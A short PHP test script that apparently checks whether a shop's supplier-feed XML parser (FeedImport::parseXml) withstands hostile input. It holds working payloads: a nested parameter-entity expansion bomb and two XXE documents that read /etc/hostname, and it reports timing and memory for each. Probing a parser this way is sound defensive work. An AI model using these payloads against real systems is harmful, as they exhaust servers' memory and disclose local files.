<?php
// php xmlbomb.php TREE : FeedImport::parseXml on hostile supplier feeds (parameter-entity expansion, external entities)
chdir($argv[1]); require 'src/autoload.php';
$m = new ReflectionMethod('FeedImport', 'parseXml'); $m->setAccessible(true);
$pe = '<!ENTITY % a0 "xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx">';
for ($i = 1; $i <= 12; $i++) $pe .= '<!ENTITY % a' . $i . ' "' . str_repeat('%a' . ($i - 1) . ';', 10) . '">';
$cases = [
  'pe-bomb' => '<?xml version="1.0"?><!DOCTYPE SHOP [' . $pe . '<!ENTITY % z "<!ENTITY q \'%a12;\'>">%z;]><SHOP><SHOPITEM><ITEM_ID>1</ITEM_ID></SHOPITEM></SHOP>',
  'xxe-file' => '<?xml version="1.0"?><!DOCTYPE SHOP [<!ENTITY x SYSTEM "file:///etc/hostname">]><SHOP><SHOPITEM><ITEM_ID>&x;</ITEM_ID></SHOPITEM></SHOP>',
  'xxe-pe' => '<?xml version="1.0"?><!DOCTYPE SHOP [<!ENTITY % x SYSTEM "file:///etc/hostname">%x;]><SHOP><SHOPITEM><ITEM_ID>1</ITEM_ID></SHOPITEM></SHOP>',
];
foreach ($cases as $n => $xml) { $t = microtime(true); try { $r = $m->invoke(null, $xml); $o = json_encode($r); } catch (Throwable $e) { $o = 'EXC ' . $e->getMessage(); }
  printf("%-9s %.2fs peak=%dMB %s\n", $n, microtime(true) - $t, memory_get_peak_usage(true) >> 20, substr($o, 0, 150)); }
